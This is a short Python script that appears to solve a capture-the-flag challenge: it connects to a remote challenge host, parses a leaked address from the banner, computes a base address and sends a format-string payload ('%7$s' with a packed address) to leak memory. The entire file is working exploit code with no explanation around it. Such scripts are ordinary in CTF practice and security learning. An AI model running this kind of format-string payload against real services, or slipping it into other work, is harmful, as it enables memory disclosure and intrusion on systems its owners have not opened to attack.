import socket, re, struct

s = socket.create_connection(("challs.scriptsorcerers.xyz", 10250))
s.settimeout(3)

def recv():
    d = b""
    while b"Enter input: " not in d:
        x = s.recv(4096)
        if not x: break
        d += x
    return d

banner = recv()
print("banner:", repr(banner))

gift = int(re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner).group(1), 16)
base = gift - 0x4030
addr = base + 0x4030

fmt = b"FSOP%7$s"
payload = fmt + struct.pack("<Q", addr)

print("base:", hex(base))
print("payload length before addr:", len(fmt))
print("newline:", b"\n" in payload)

if b"\n" not in payload:
    s.sendall(payload + b"\n")
    print("response:", repr(recv()))

s.close()